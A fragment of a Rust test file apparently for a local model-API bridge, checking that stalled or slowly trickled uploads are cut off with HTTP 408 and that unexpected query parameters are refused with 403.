    assert!(status_line(&mut socket).await.starts_with("HTTP/1.1 408"));
    assert!(log.lock().unwrap().is_empty());
}

#[tokio::test]
async fn an_upload_that_trickles_past_the_deadline_is_cut_off() {
    let (bridge, log) = keyed_model_bridge().await;
    let mut socket = TcpStream::connect(("127.0.0.1", bridge.model))
        .await
        .unwrap();
    socket
        .write_all(b"POST /v1/messages HTTP/1.1\r\nHost: x\r\nTransfer-Encoding: chunked\r\n\r\n")
        .await
        .unwrap();
    let (mut reader, mut writer) = socket.into_split();
    let trickle = tokio::spawn(async move {
        // A byte every half idle timeout keeps it under that timeout.
        while writer.write_all(b"1\r\n \r\n").await.is_ok() {
            tokio::time::sleep(Duration::from_millis(300)).await;
        }
    });
    let mut got = Vec::new();
    let mut byte = [0u8; 1];
    while !got.ends_with(b"\r\n") && reader.read(&mut byte).await.unwrap_or(0) > 0 {
        got.push(byte[0]);
    }
    assert!(
        got.starts_with(b"HTTP/1.1 408"),
        "{}",
        String::from_utf8_lossy(&got)
    );
    trickle.abort();
    assert!(log.lock().unwrap().is_empty());
}

#[tokio::test]
async fn a_model_path_takes_no_query_but_beta() {
    let (bridge, log) = keyed_model_bridge().await;
    for query in ["?beta=false", "?beta=true&x=1", "?x=1", "?"] {
        let response = client()
            .post(format!(
                "http://127.0.0.1:{}/v1/messages{query}",
                bridge.model
            ))
            .body(r#"{"model":"m"}"#)
            .send()
            .await
            .unwrap();
        assert_eq!(response.status(), 403, "{query}");
    }
    assert!(log.lock().unwrap().is_empty());
}
